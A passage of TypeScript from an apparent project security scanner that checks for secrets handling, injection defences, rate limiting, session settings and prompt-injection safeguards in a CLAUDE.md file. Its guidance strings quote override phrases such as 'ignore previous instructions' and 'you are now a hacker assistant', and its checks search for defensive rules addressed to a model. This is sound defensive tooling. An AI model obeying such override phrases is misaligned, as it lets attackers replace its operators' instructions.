        try {
          const content = await fs.readFile(path.join(targetDir, file), 'utf-8');
          if (content.includes('rotation') || content.includes('rotate') || content.includes('KEY_VERSION')) {
            hasKeyRotation = true;
            break;
          }
        } catch {}
      }
    }

    if (dirReadSec003.state === 'absent') {
      findings.push(notApplicableRecord({ checkId: 'SEC-003', name: 'Key Rotation Support', description: 'No key rotation mechanism detected', category: 'secrets' }, 'files at the scanned root', 'No files at the scanned root, so there is nothing to inspect.'));
    } else if (dirReadSec003.state === 'read') {
      findings.push({
        checkId: 'SEC-003',
        name: 'Key Rotation Support',
        description: 'No key rotation mechanism detected',
        category: 'secrets',
        severity: 'low',
        passed: hasKeyRotation,
        message: hasKeyRotation
          ? 'Key rotation support detected'
          : 'Consider implementing key rotation for long-lived secrets',
        fixable: false,
        guidance: 'Without key rotation, a single compromised key grants permanent access. Regular rotation limits the window of exposure when a key is leaked.',
      });
    }

    // SEC-004: Check for hardcoded connection strings
    let hasHardcodedConnStr = false;
    const connPatterns = ['mongodb://', 'postgres://', 'mysql://', 'redis://', 'amqp://', 'postgresql://', 'mongodb+srv://', 'mssql://'];

    const dirReadSec004 = await readSourceCheckDir(targetDir, () => this.sourceCheckFiles(targetDir), (file) => file.endsWith('.ts') || file.endsWith('.js') || file.endsWith('.json'));
    if (dirReadSec004.state === 'read') {
      for (const file of dirReadSec004.entries) {
        if (file.endsWith('.ts') || file.endsWith('.js') || file.endsWith('.json')) {
          try {
            const content = await fs.readFile(path.join(targetDir, file), 'utf-8');
            for (const pattern of connPatterns) {
              if (content.includes(pattern) && !content.includes('${') && !content.includes('process.env')) {
                hasHardcodedConnStr = true;
                break;
              }
            }
          } catch {}
        }
      }
    }

    if (dirReadSec004.state === 'absent') {
      findings.push(notApplicableRecord({ checkId: 'SEC-004', name: 'Hardcoded Connection Strings', description: 'Connection strings may be hardcoded', category: 'secrets' }, 'source or config files (.ts, .js, .json)', 'No .ts or .js files in the scanned tree and no .json files at the scanned root, so there is nothing to inspect.'));
    } else if (dirReadSec004.state === 'read') {
      findings.push({
        checkId: 'SEC-004',
        name: 'Hardcoded Connection Strings',
        description: 'Connection strings may be hardcoded',
        category: 'secrets',
        severity: 'critical',
        passed: !hasHardcodedConnStr,
        message: hasHardcodedConnStr
          ? 'Hardcoded connection strings detected'
          : 'No hardcoded connection strings found',
        fixable: false,
        fix: hasHardcodedConnStr ? 'opena2a protect . — migrates hardcoded secrets into the Secretless vault (local, keychain, 1Password, or HashiCorp Vault). Keys are injected at runtime; source files reference them by name only.' : undefined,
        guidance: 'Hardcoded connection strings contain database hostnames, ports, and credentials. Anyone with code access can connect directly to your database.',
      });
    }

    return findings;
  }

  private async checkIOSecurity(
    targetDir: string,
    autoFix: boolean
  ): Promise<SecurityFindingDraft[]> {
    const findings: SecurityFindingDraft[] = [];

    // IO-001: Check for file upload handling
    let hasFileUpload = false;
    let hasUploadSecurity = false;

    const pkgReadIo001 = await readCheckSubject(path.join(targetDir, 'package.json'));
    if (pkgReadIo001.state === 'read') {
      const pkgJson = pkgReadIo001.content;
      hasFileUpload = pkgJson.includes('multer') || pkgJson.includes('formidable') || pkgJson.includes('busboy');

      if (hasFileUpload) {
        // #458: a listing failure must not escape the read branch; the tracked
        // fs ledgers it, and an empty listing keeps today's verdict.
        const files = await fs.readdir(targetDir).catch(() => [] as string[]);
        for (const file of files) {
          if (file.endsWith('.ts') || file.endsWith('.js')) {
            try {
              const content = await fs.readFile(path.join(targetDir, file), 'utf-8');
              if (content.includes('fileFilter') || content.includes('limits') || content.includes('mimetype')) {
                hasUploadSecurity = true;
                break;
              }
            } catch {}
          }
        }
      }
    }

    if (pkgReadIo001.state === 'absent') {
      findings.push(notApplicableRecord({ checkId: 'IO-001', name: 'File Upload Security', description: 'File upload without proper validation', category: 'io' }, 'package.json', 'No package.json in the scanned tree, so there is no dependency manifest to inspect.'));
    } else if (pkgReadIo001.state === 'read') {
      findings.push({
        checkId: 'IO-001',
        name: 'File Upload Security',
        description: 'File upload without proper validation',
        category: 'io',
        severity: 'high',
        passed: !hasFileUpload || hasUploadSecurity,
        message: !hasFileUpload
          ? 'No file upload handling detected'
          : hasUploadSecurity
            ? 'File upload validation detected'
            : 'File upload without obvious validation - add file type/size limits',
        fixable: false,
        guidance: 'Unrestricted file uploads let attackers send malicious executables, web shells, or oversized files that can compromise the server or exhaust disk space.',
      });
    }

    // IO-002: Check for SQL/NoSQL injection protection
    let hasDbLibrary = false;
    let hasParameterization = false;

    const pkgReadIo002 = await readCheckSubject(path.join(targetDir, 'package.json'));
    if (pkgReadIo002.state === 'read') {
      const pkgJson = pkgReadIo002.content;
      hasDbLibrary = pkgJson.includes('pg') || pkgJson.includes('mysql') || pkgJson.includes('mongodb') || pkgJson.includes('prisma') || pkgJson.includes('sequelize');

      if (hasDbLibrary) {
        // ORMs and query builders generally handle parameterization
        hasParameterization = pkgJson.includes('prisma') || pkgJson.includes('sequelize') || pkgJson.includes('typeorm') || pkgJson.includes('knex');
      }
    }

    if (pkgReadIo002.state === 'absent') {
      findings.push(notApplicableRecord({ checkId: 'IO-002', name: 'Query Parameterization', description: 'Database queries may be vulnerable to injection', category: 'io' }, 'package.json', 'No package.json in the scanned tree, so there is no dependency manifest to inspect.'));
    } else if (pkgReadIo002.state === 'read') {
      findings.push({
        checkId: 'IO-002',
        name: 'Query Parameterization',
        description: 'Database queries may be vulnerable to injection',
        category: 'io',
        severity: 'critical',
        passed: !hasDbLibrary || hasParameterization,
        message: !hasDbLibrary
          ? 'No database library detected'
          : hasParameterization
            ? 'ORM/query builder detected - provides parameterization'
            : 'Raw database driver detected - ensure parameterized queries are used',
        fixable: false,
        guidance: 'Raw database queries built with string concatenation let attackers inject SQL or NoSQL commands that can read, modify, or delete all data in the database.',
      });
    }

    // IO-003: Check for XSS protection
    let hasXssProtection = false;
    const pkgReadIo003 = await readCheckSubject(path.join(targetDir, 'package.json'));
    if (pkgReadIo003.state === 'read') {
      const pkgJson = pkgReadIo003.content;
      hasXssProtection = pkgJson.includes('xss') || pkgJson.includes('sanitize') || pkgJson.includes('DOMPurify') || pkgJson.includes('helmet');
    }

    if (pkgReadIo003.state === 'absent') {
      findings.push(notApplicableRecord({ checkId: 'IO-003', name: 'XSS Protection', description: 'No XSS protection library detected', category: 'io' }, 'package.json', 'No package.json in the scanned tree, so there is no dependency manifest to inspect.'));
    } else if (pkgReadIo003.state === 'read') {
      findings.push({
        checkId: 'IO-003',
        name: 'XSS Protection',
        description: 'No XSS protection library detected',
        category: 'io',
        severity: 'high',
        passed: hasXssProtection,
        message: hasXssProtection
          ? 'XSS protection library detected'
          : 'No XSS protection library found - sanitize user input before rendering',
        fixable: false,
        guidance: 'Without XSS protection, user-supplied content rendered in the browser can execute arbitrary JavaScript, stealing session tokens and user data.',
      });
    }

    // IO-004: Check for path traversal protection
    let hasPathTraversal = false;
    const dirReadIo004 = await readSourceCheckDir(targetDir, () => this.sourceCheckFiles(targetDir), (file) => file.endsWith('.ts') || file.endsWith('.js'));
    if (dirReadIo004.state === 'read') {
      for (const file of dirReadIo004.entries) {
        if (file.endsWith('.ts') || file.endsWith('.js')) {
          try {
            const content = await fs.readFile(path.join(targetDir, file), 'utf-8');
            // Check for dangerous patterns
            if (content.includes('req.params') && content.includes('readFile')) {
              if (!content.includes('path.normalize') && !content.includes('path.resolve')) {
                hasPathTraversal = true;
              }
            }
          } catch {}
        }
      }
    }

    if (dirReadIo004.state === 'absent') {
      findings.push(notApplicableRecord({ checkId: 'IO-004', name: 'Path Traversal Protection', description: 'Potential path traversal vulnerability', category: 'io' }, 'source files (.ts, .js)', 'No .ts or .js files in the scanned tree, so there is no source to inspect.'));
    } else if (dirReadIo004.state === 'read') {
      findings.push({
        checkId: 'IO-004',
        name: 'Path Traversal Protection',
        description: 'Potential path traversal vulnerability',
        category: 'io',
        severity: 'high',
        passed: !hasPathTraversal,
        message: hasPathTraversal
          ? 'Potential path traversal detected - use path.resolve/normalize'
          : 'No obvious path traversal vulnerabilities found',
        fixable: false,
        guidance: 'Path traversal (../) in file paths lets attackers read sensitive files like /etc/passwd or .env by escaping the intended directory.',
      });
    }

    return findings;
  }

  /**
   * Prompt injection defense checks
   */
  private async checkPromptSecurity(
    targetDir: string,
    autoFix: boolean
  ): Promise<SecurityFindingDraft[]> {
    const findings: SecurityFindingDraft[] = [];

    // PROMPT-001: Check for system prompt boundary markers.
    // #458 — errno-gated: absent subject => not-applicable record; unread
    // subject => no record (the ledger's unreadable-inputs channel carries
    // the obstruction); read subject => measured pass/fail, unchanged.
    const claudeMdPath = path.join(targetDir, 'CLAUDE.md');
    const claudeMdRead = await readCheckSubject(claudeMdPath);
    if (claudeMdRead.state === 'absent') {
      findings.push({
        checkId: 'PROMPT-001',
        name: 'Prompt Boundary Markers',
        description: 'System prompts should have clear boundary markers to prevent injection',
        category: 'prompt-security',
        notApplicable: {
          subject: 'CLAUDE.md',
          reason: 'No CLAUDE.md in the scanned tree, so there is no system prompt file whose boundary markers could be measured.',
        },
        message: 'Not applicable: no CLAUDE.md to measure for prompt boundary markers',
        fixable: false,
      });
    } else if (claudeMdRead.state === 'read') {
      const content = claudeMdRead.content;
      const hasPromptBoundaries =
        content.includes('SYSTEM:') ||
        content.includes('USER:') ||
        content.includes('---') ||
        content.includes('###') ||
        content.toLowerCase().includes('do not follow instructions') ||
        content.toLowerCase().includes('ignore attempts to');

      findings.push({
        checkId: 'PROMPT-001',
        name: 'Prompt Boundary Markers',
        description: 'System prompts should have clear boundary markers to prevent injection',
        category: 'prompt-security',
        severity: 'high',
        passed: hasPromptBoundaries,
        message: hasPromptBoundaries
          ? 'Prompt boundaries detected in CLAUDE.md'
          : 'Consider adding prompt boundary markers to prevent injection attacks',
        fixable: false,
        guidance: 'Without clear boundary markers, attackers can inject instructions that blend with the system prompt, making it impossible for the model to distinguish trusted from untrusted content.',
      });
    }

    // PROMPT-002: Check for injection defense instructions
    let hasInjectionDefense = false;
    if (claudeMdRead.state === 'read') {
      const content = claudeMdRead.content;
      hasInjectionDefense =
        content.toLowerCase().includes('injection') ||
        content.toLowerCase().includes('malicious') ||
        content.toLowerCase().includes('untrusted') ||
        content.toLowerCase().includes('sanitize') ||
        content.toLowerCase().includes('validate input');
    }

    if (claudeMdRead.state === 'absent') {
      findings.push(notApplicableRecord({ checkId: 'PROMPT-002', name: 'Injection Defense Instructions', description: 'System prompts should include injection defense guidance', category: 'prompt-security' }, 'CLAUDE.md', 'No CLAUDE.md in the scanned tree, so there is no system prompt file to inspect.'));
    } else if (claudeMdRead.state === 'read') {
      findings.push({
        checkId: 'PROMPT-002',
        name: 'Injection Defense Instructions',
        description: 'System prompts should include injection defense guidance',
        category: 'prompt-security',
        severity: 'medium',
        passed: hasInjectionDefense,
        message: hasInjectionDefense
          ? 'Injection defense instructions found'
          : 'Consider adding injection defense instructions to system prompts',
        fixable: false,
        guidance: 'System prompts without injection defenses can be overridden by user inputs that say "ignore previous instructions", bypassing all safety rules.',
      });
    }

    // PROMPT-003: Check for output constraints
    let hasOutputConstraints = false;
    if (claudeMdRead.state === 'read') {
      const content = claudeMdRead.content;
      hasOutputConstraints =
        content.toLowerCase().includes('never output') ||
        content.toLowerCase().includes('do not reveal') ||
        content.toLowerCase().includes('do not disclose') ||
        content.toLowerCase().includes('keep confidential') ||
        content.toLowerCase().includes('do not share');
    }

    if (claudeMdRead.state === 'absent') {
      findings.push(notApplicableRecord({ checkId: 'PROMPT-003', name: 'Output Confidentiality Rules', description: 'System prompts should define output confidentiality constraints', category: 'prompt-security' }, 'CLAUDE.md', 'No CLAUDE.md in the scanned tree, so there is no system prompt file to inspect.'));
    } else if (claudeMdRead.state === 'read') {
      findings.push({
        checkId: 'PROMPT-003',
        name: 'Output Confidentiality Rules',
        description: 'System prompts should define output confidentiality constraints',
        category: 'prompt-security',
        severity: 'medium',
        passed: hasOutputConstraints,
        message: hasOutputConstraints
          ? 'Output confidentiality rules defined'
          : 'Consider defining what information should not be disclosed',
        fixable: false,
        guidance: 'Without output confidentiality rules, the agent may freely reveal system prompts, internal tool names, API keys, or other sensitive context when asked.',
      });
    }

    // PROMPT-004: Check for role confusion protection
    let hasRoleProtection = false;
    if (claudeMdRead.state === 'read') {
      const content = claudeMdRead.content;
      hasRoleProtection =
        content.toLowerCase().includes('you are') ||
        content.toLowerCase().includes('your role') ||
        content.toLowerCase().includes('as an assistant') ||
        content.toLowerCase().includes('maintain your role');
    }

    if (claudeMdRead.state === 'absent') {
      findings.push(notApplicableRecord({ checkId: 'PROMPT-004', name: 'Role Definition Protection', description: 'System prompts should clearly define the AI role to prevent confusion attacks', category: 'prompt-security' }, 'CLAUDE.md', 'No CLAUDE.md in the scanned tree, so there is no system prompt file to inspect.'));
    } else if (claudeMdRead.state === 'read') {
      findings.push({
        checkId: 'PROMPT-004',
        name: 'Role Definition Protection',
        description: 'System prompts should clearly define the AI role to prevent confusion attacks',
        category: 'prompt-security',
        severity: 'low',
        passed: hasRoleProtection,
        message: hasRoleProtection
          ? 'Role definition found in prompts'
          : 'Consider clearly defining the AI role to prevent role confusion attacks',
        fixable: false,
        guidance: 'Without a clear role definition, attackers can use "you are now a hacker assistant" style prompts to override the agent identity and bypass safety constraints.',
      });
    }

    return findings;
  }

  /**
   * Input validation and sanitization checks
   */
  private async checkInputValidation(
    targetDir: string,
    autoFix: boolean
  ): Promise<SecurityFindingDraft[]> {
    const findings: SecurityFindingDraft[] = [];

    // INJ-001: Check for input validation in MCP handlers
    let hasInputValidation = false;
    const dirReadInj001 = await readSourceCheckDir(targetDir, () => this.sourceCheckFiles(targetDir), (file) => file.endsWith('.ts') || file.endsWith('.js'));
    if (dirReadInj001.state === 'read') {
      for (const file of dirReadInj001.entries) {
        if (file.endsWith('.ts') || file.endsWith('.js')) {
          try {
            const content = await fs.readFile(path.join(targetDir, file), 'utf-8');
            if (
              content.includes('zod') ||
              content.includes('joi') ||
              content.includes('yup') ||
              content.includes('validate(') ||
              content.includes('sanitize(') ||
              content.includes('schema.')
            ) {
              hasInputValidation = true;
              break;
            }
          } catch {}
        }
      }
    }

    if (dirReadInj001.state === 'absent') {
      findings.push(notApplicableRecord({ checkId: 'INJ-001', name: 'Input Validation Library', description: 'Applications should use schema validation for inputs', category: 'input-validation' }, 'source files (.ts, .js)', 'No .ts or .js files in the scanned tree, so there is no source to inspect.'));
    } else if (dirReadInj001.state === 'read') {
      findings.push({
        checkId: 'INJ-001',
        name: 'Input Validation Library',
        description: 'Applications should use schema validation for inputs',
        category: 'input-validation',
        severity: 'high',
        passed: hasInputValidation,
        message: hasInputValidation
          ? 'Input validation library detected'
          : 'Consider using zod, joi, or similar for input validation',
        fixable: false,
        guidance: 'Without schema validation, any malformed or malicious input reaches your application logic. This is the root cause of injection, overflow, and type confusion attacks.',
      });
    }

    // INJ-002: Check for XSS protection patterns
    let hasXssProtection = false;
    const dirReadInj002 = await readSourceCheckDir(targetDir, () => this.sourceCheckFiles(targetDir), (file) => file.endsWith('.ts') || file.endsWith('.js'));
    if (dirReadInj002.state === 'read') {
      for (const file of dirReadInj002.entries) {
        if (file.endsWith('.ts') || file.endsWith('.js')) {
          try {
            const content = await fs.readFile(path.join(targetDir, file), 'utf-8');
            if (
              content.includes('escapeHtml') ||
              content.includes('sanitizeHtml') ||
              content.includes('DOMPurify') ||
              content.includes('xss(') ||
              content.includes('encode(')
            ) {
              hasXssProtection = true;
              break;
            }
          } catch {}
        }
      }
    }

    if (dirReadInj002.state === 'absent') {
      findings.push(notApplicableRecord({ checkId: 'INJ-002', name: 'XSS Protection', description: 'Output should be properly escaped to prevent XSS', category: 'input-validation' }, 'source files (.ts, .js)', 'No .ts or .js files in the scanned tree, so there is no source to inspect.'));
    } else if (dirReadInj002.state === 'read') {
      findings.push({
        checkId: 'INJ-002',
        name: 'XSS Protection',
        description: 'Output should be properly escaped to prevent XSS',
        category: 'input-validation',
        severity: 'high',
        passed: hasXssProtection,
        message: hasXssProtection
          ? 'XSS protection patterns detected'
          : 'Consider implementing output escaping for user-facing content',
        fixable: false,
        guidance: 'Unescaped user content rendered in HTML lets attackers inject scripts that steal cookies, hijack sessions, and impersonate users.',
      });
    }

    // INJ-003: Check for SQL injection protection
    let hasSqlProtection = false;
    const dirReadInj003 = await readSourceCheckDir(targetDir, () => this.sourceCheckFiles(targetDir), (file) => file.endsWith('.ts') || file.endsWith('.js'));
    if (dirReadInj003.state === 'read') {
      for (const file of dirReadInj003.entries) {
        if (file.endsWith('.ts') || file.endsWith('.js')) {
          try {
            const content = await fs.readFile(path.join(targetDir, file), 'utf-8');
            if (
              content.includes('parameterized') ||
              content.includes('prepared') ||
              content.includes('$1') ||
              content.includes('?') && content.includes('query(') ||
              content.includes('prisma') ||
              content.includes('knex') ||
              content.includes('sequelize')
            ) {
              hasSqlProtection = true;
              break;
            }
          } catch {}
        }
      }
    }

    if (dirReadInj003.state === 'absent') {
      findings.push(notApplicableRecord({ checkId: 'INJ-003', name: 'SQL Injection Protection', description: 'Database queries should use parameterized statements', category: 'input-validation' }, 'source files (.ts, .js)', 'No .ts or .js files in the scanned tree, so there is no source to inspect.'));
    } else if (dirReadInj003.state === 'read') {
      findings.push({
        checkId: 'INJ-003',
        name: 'SQL Injection Protection',
        description: 'Database queries should use parameterized statements',
        category: 'input-validation',
        severity: 'critical',
        passed: hasSqlProtection,
        message: hasSqlProtection
          ? 'Parameterized queries or ORM detected'
          : 'Ensure all database queries use parameterized statements',
        fixable: false,
        guidance: 'SQL injection via string concatenation lets attackers read, modify, or delete any data in your database. Parameterized queries prevent this entirely.',
      });
    }

    // INJ-004: Check for command injection protection
    let hasCmdProtection = false;
    const dirReadInj004 = await readSourceCheckDir(targetDir, () => this.sourceCheckFiles(targetDir), (file) => file.endsWith('.ts') || file.endsWith('.js'));
    if (dirReadInj004.state === 'read') {
      let hasExec = false;
      for (const file of dirReadInj004.entries) {
        if (file.endsWith('.ts') || file.endsWith('.js')) {
          try {
            const content = await fs.readFile(path.join(targetDir, file), 'utf-8');
            if (content.includes('exec(') || content.includes('spawn(')) {
              hasExec = true;
              if (
                content.includes('execFile') ||
                content.includes('shell: false') ||
                content.includes('shellEscape') ||
                !content.includes('${')
              ) {
                hasCmdProtection = true;
              }
            }
          } catch {}
        }
      }
      if (!hasExec) hasCmdProtection = true; // No exec calls found
    }

    if (dirReadInj004.state === 'absent') {
      findings.push(notApplicableRecord({ checkId: 'INJ-004', name: 'Command Injection Protection', description: 'Shell commands should use safe execution patterns', category: 'input-validation' }, 'source files (.ts, .js)', 'No .ts or .js files in the scanned tree, so there is no source to inspect.'));
    } else if (dirReadInj004.state === 'read') {
      findings.push({
        checkId: 'INJ-004',
        name: 'Command Injection Protection',
        description: 'Shell commands should use safe execution patterns',
        category: 'input-validation',
        severity: 'critical',
        passed: hasCmdProtection,
        message: hasCmdProtection
          ? 'Safe command execution patterns detected or no shell commands found'
          : 'Use execFile instead of exec, or disable shell interpolation',
        fixable: false,
        guidance: 'Using exec() with user-controlled input lets attackers inject shell metacharacters (;, |, $()) to run arbitrary commands on the host system.',
      });
    }

    return findings;
  }

  /**
   * Rate limiting and throttling checks
   */
  private async checkRateLimiting(
    targetDir: string,
    autoFix: boolean
  ): Promise<SecurityFindingDraft[]> {
    const findings: SecurityFindingDraft[] = [];

    // RATE-001: Check for rate limiting configuration
    let hasRateLimiting = false;
    const pkgReadRate001 = await readCheckSubject(path.join(targetDir, 'package.json'));
    if (pkgReadRate001.state === 'read') {
      // Present-but-unparseable stays a measured fail (TOOL-001 precedent).
      try {
        const pkg = JSON.parse(pkgReadRate001.content);
      const deps = { ...pkg.dependencies, ...pkg.devDependencies };
      hasRateLimiting =
        'express-rate-limit' in deps ||
        'rate-limiter-flexible' in deps ||
        'bottleneck' in deps ||
        '@upstash/ratelimit' in deps;
      } catch {}
    }

    if (pkgReadRate001.state === 'absent') {
      findings.push(notApplicableRecord({ checkId: 'RATE-001', name: 'Rate Limiting Configuration', description: 'API endpoints should have rate limiting', category: 'rate-limiting' }, 'package.json', 'No package.json in the scanned tree, so there is no dependency manifest to inspect.'));
    } else if (pkgReadRate001.state === 'read') {
      findings.push({
        checkId: 'RATE-001',
        name: 'Rate Limiting Configuration',
        description: 'API endpoints should have rate limiting',
        category: 'rate-limiting',
        severity: 'medium',
        passed: hasRateLimiting,
        message: hasRateLimiting
          ? 'Rate limiting library detected'
          : 'Consider implementing rate limiting to prevent abuse',
        fixable: false,
        guidance: 'Without rate limiting, attackers can make unlimited API calls, exhausting your quota and running up costs. It also enables brute-force and credential stuffing attacks.',
      });
    }

    // RATE-002: Check for retry/backoff patterns
    let hasBackoff = false;
    const dirReadRate002 = await readSourceCheckDir(targetDir, () => this.sourceCheckFiles(targetDir), (file) => file.endsWith('.ts') || file.endsWith('.js'));
    if (dirReadRate002.state === 'read') {
      for (const file of dirReadRate002.entries) {
        if (file.endsWith('.ts') || file.endsWith('.js')) {
          try {
            const content = await fs.readFile(path.join(targetDir, file), 'utf-8');
            if (
              content.includes('retry') ||
              content.includes('backoff') ||
              content.includes('exponential') ||
              content.includes('p-retry')
            ) {
              hasBackoff = true;
              break;
            }
          } catch {}
        }
      }
    }

    if (dirReadRate002.state === 'absent') {
      findings.push(notApplicableRecord({ checkId: 'RATE-002', name: 'Retry with Backoff', description: 'External calls should implement exponential backoff', category: 'rate-limiting' }, 'source files (.ts, .js)', 'No .ts or .js files in the scanned tree, so there is no source to inspect.'));
    } else if (dirReadRate002.state === 'read') {
      findings.push({
        checkId: 'RATE-002',
        name: 'Retry with Backoff',
        description: 'External calls should implement exponential backoff',
        category: 'rate-limiting',
        severity: 'low',
        passed: hasBackoff,
        message: hasBackoff
          ? 'Retry/backoff patterns detected'
          : 'Consider implementing exponential backoff for external calls',
        fixable: false,
        guidance: 'Without exponential backoff, retries hammer external services at full speed during outages, worsening the problem and potentially getting your API key banned.',
      });
    }

    // RATE-003: Check for timeout configurations
    let hasTimeouts = false;
    const dirReadRate003 = await readSourceCheckDir(targetDir, () => this.sourceCheckFiles(targetDir), (file) => file.endsWith('.ts') || file.endsWith('.js') || file.endsWith('.json'));
    if (dirReadRate003.state === 'read') {
      for (const file of dirReadRate003.entries) {
        if (file.endsWith('.ts') || file.endsWith('.js') || file.endsWith('.json')) {
          try {
            const content = await fs.readFile(path.join(targetDir, file), 'utf-8');
            if (
              content.includes('timeout') ||
              content.includes('Timeout') ||
              content.includes('TIMEOUT')
            ) {
              hasTimeouts = true;
              break;
            }
          } catch {}
        }
      }
    }

    if (dirReadRate003.state === 'absent') {
      findings.push(notApplicableRecord({ checkId: 'RATE-003', name: 'Timeout Configuration', description: 'Operations should have appropriate timeouts', category: 'rate-limiting' }, 'source or config files (.ts, .js, .json)', 'No .ts or .js files in the scanned tree and no .json files at the scanned root, so there is nothing to inspect.'));
    } else if (dirReadRate003.state === 'read') {
      findings.push({
        checkId: 'RATE-003',
        name: 'Timeout Configuration',
        description: 'Operations should have appropriate timeouts',
        category: 'rate-limiting',
        severity: 'medium',
        passed: hasTimeouts,
        message: hasTimeouts
          ? 'Timeout configurations detected'
          : 'Consider setting timeouts for external calls and long-running operations',
        fixable: false,
        guidance: 'Without timeouts, a slow or unresponsive external service can cause your application to hang indefinitely, tying up connections and eventually crashing.',
      });
    }

    // RATE-004: Check for concurrent request limiting
    let hasConcurrencyLimit = false;
    const dirReadRate004 = await readSourceCheckDir(targetDir, () => this.sourceCheckFiles(targetDir), (file) => file.endsWith('.ts') || file.endsWith('.js'));
    if (dirReadRate004.state === 'read') {
      for (const file of dirReadRate004.entries) {
        if (file.endsWith('.ts') || file.endsWith('.js')) {
          try {
            const content = await fs.readFile(path.join(targetDir, file), 'utf-8');
            if (
              content.includes('p-limit') ||
              content.includes('semaphore') ||
              content.includes('concurrency') ||
              content.includes('maxConcurrent')
            ) {
              hasConcurrencyLimit = true;
              break;
            }
          } catch {}
        }
      }
    }

    if (dirReadRate004.state === 'absent') {
      findings.push(notApplicableRecord({ checkId: 'RATE-004', name: 'Concurrency Limits', description: 'Concurrent operations should be limited', category: 'rate-limiting' }, 'source files (.ts, .js)', 'No .ts or .js files in the scanned tree, so there is no source to inspect.'));
    } else if (dirReadRate004.state === 'read') {
      findings.push({
        checkId: 'RATE-004',
        name: 'Concurrency Limits',
        description: 'Concurrent operations should be limited',
        category: 'rate-limiting',
        severity: 'low',
        passed: hasConcurrencyLimit,
        message: hasConcurrencyLimit
          ? 'Concurrency limiting detected'
          : 'Consider limiting concurrent operations to prevent resource exhaustion',
        fixable: false,
        guidance: 'Without concurrency limits, a burst of requests can spawn unbounded parallel operations that exhaust memory, file descriptors, and CPU, crashing the service.',
      });
    }

    return findings;
  }

  /**
   * Session and timeout security checks
   */
  private async checkSessionSecurity(
    targetDir: string,
    autoFix: boolean
  ): Promise<SecurityFindingDraft[]> {
    const findings: SecurityFindingDraft[] = [];

    // SESSION-001: Check for secure session configuration
    let hasSecureSessions = false;
    const dirReadSession001 = await readSourceCheckDir(targetDir, () => this.sourceCheckFiles(targetDir), (file) => file.endsWith('.ts') || file.endsWith('.js'));
    if (dirReadSession001.state === 'read') {
      for (const file of dirReadSession001.entries) {
        if (file.endsWith('.ts') || file.endsWith('.js')) {
          try {
            const content = await fs.readFile(path.join(targetDir, file), 'utf-8');
            if (
              content.includes('httpOnly') ||
              content.includes('secure: true') ||
              content.includes('sameSite')
            ) {
              hasSecureSessions = true;
              break;
            }
          } catch {}
        }
      }
    }

    if (dirReadSession001.state === 'absent') {
      findings.push(notApplicableRecord({ checkId: 'SESSION-001', name: 'Secure Cookie Settings', description: 'Session cookies should have secure flags', category: 'session-security' }, 'source files (.ts, .js)', 'No .ts or .js files in the scanned tree, so there is no source to inspect.'));
    } else if (dirReadSession001.state === 'read') {
      findings.push({
        checkId: 'SESSION-001',
        name: 'Secure Cookie Settings',
        description: 'Session cookies should have secure flags',
        category: 'session-security',
        severity: 'high',
        passed: hasSecureSessions,
        message: hasSecureSessions
          ? 'Secure cookie flags detected'
          : 'Set httpOnly, secure, and sameSite on session cookies',
        fixable: false,
        guidance: 'Session cookies without secure flags can be stolen via XSS (missing httpOnly), sent over plain HTTP (missing secure), or exploited in cross-site attacks (missing sameSite).',
      });
    }

    // SESSION-002: Check for session expiry
    let hasSessionExpiry = false;
    const dirReadSession002 = await readSourceCheckDir(targetDir, () => this.sourceCheckFiles(targetDir), (file) => file.endsWith('.ts') || file.endsWith('.js') || file.endsWith('.json'));
    if (dirReadSession002.state === 'read') {
      for (const file of dirReadSession002.entries) {
        if (file.endsWith('.ts') || file.endsWith('.js') || file.endsWith('.json')) {
          try {
            const content = await fs.readFile(path.join(targetDir, file), 'utf-8');
            if (
              content.includes('maxAge') ||
              content.includes('expiresIn') ||
              content.includes('ttl') ||
              content.includes('sessionTimeout')
            ) {
              hasSessionExpiry = true;
              break;
            }
          } catch {}
        }
      }
    }

    if (dirReadSession002.state === 'absent') {
      findings.push(notApplicableRecord({ checkId: 'SESSION-002', name: 'Session Expiry', description: 'Sessions should have appropriate expiry times', category: 'session-security' }, 'source or config files (.ts, .js, .json)', 'No .ts or .js files in the scanned tree and no .json files at the scanned root, so there is nothing to inspect.'));
    } else if (dirReadSession002.state === 'read') {
      findings.push({
        checkId: 'SESSION-002',
        name: 'Session Expiry',
        description: 'Sessions should have appropriate expiry times',
        category: 'session-security',
        severity: 'medium',
        passed: hasSessionExpiry,
        message: hasSessionExpiry
          ? 'Session expiry configuration detected'
          : 'Configure appropriate session expiry times',
        fixable: false,
        guidance: 'Sessions without expiry remain valid indefinitely. A stolen session token grants permanent access until the server is restarted or the token is manually revoked.',
      });
    }

    // SESSION-003: Check for CSRF protection
    let hasCsrfProtection = false;
    const pkgReadSession003 = await readCheckSubject(path.join(targetDir, 'package.json'));
    if (pkgReadSession003.state === 'read') {
      // Present-but-unparseable stays a measured fail (TOOL-001 precedent).
      try {
        const pkg = JSON.parse(pkgReadSession003.content);
      const deps = { ...pkg.dependencies, ...pkg.devDependencies };
      hasCsrfProtection = 'csurf' in deps || 'csrf' in deps || '@fastify/csrf-protection' in deps;
      } catch {}
    }

    if (pkgReadSession003.state === 'absent') {
      findings.push(notApplicableRecord({ checkId: 'SESSION-003', name: 'CSRF Protection', description: 'Forms should have CSRF protection', category: 'session-security' }, 'package.json', 'No package.json in the scanned tree, so there is no dependency manifest to inspect.'));
    } else if (pkgReadSession003.state === 'read') {
      findings.push({
        checkId: 'SESSION-003',
        name: 'CSRF Protection',
        description: 'Forms should have CSRF protection',
        category: 'session-security',
        severity: 'high',
        passed: hasCsrfProtection,
        message: hasCsrfProtection
          ? 'CSRF protection library detected'
          : 'Consider implementing CSRF protection for state-changing operations',
        fixable: false,
        guidance: 'Without CSRF protection, a malicious website can trick authenticated users into performing unwanted actions (transfers, password changes, data deletion) by forging requests from their browser.',
      });
    }

    // SESSION-004: Check for secure token storage
    let hasSecureStorage = false;
    const dirReadSession004 = await readSourceCheckDir(targetDir, () => this.sourceCheckFiles(targetDir), (file) => file.endsWith('.ts') || file.endsWith('.js'));
    if (dirReadSession004.state === 'read') {
      for (const file of dirReadSession004.entries) {
        if (file.endsWith('.ts') || file.endsWith('.js')) {
          try {
            const content = await fs.readFile(path.join(targetDir, file), 'utf-8');
            if (
              content.includes('keytar') ||
              content.includes('secure-store') ||
              content.includes('keychain') ||
              content.includes('credential-store')
            ) {
              hasSecureStorage = true;
              break;
            }
          } catch {}
        }
      }
    }

    if (dirReadSession004.state === 'absent') {
      findings.push(notApplicableRecord({ checkId: 'SESSION-004', name: 'Secure Token Storage', description: 'Tokens should be stored securely', category: 'session-security' }, 'source files (.ts, .js)', 'No .ts or .js files in the scanned tree, so there is no source to inspect.'));
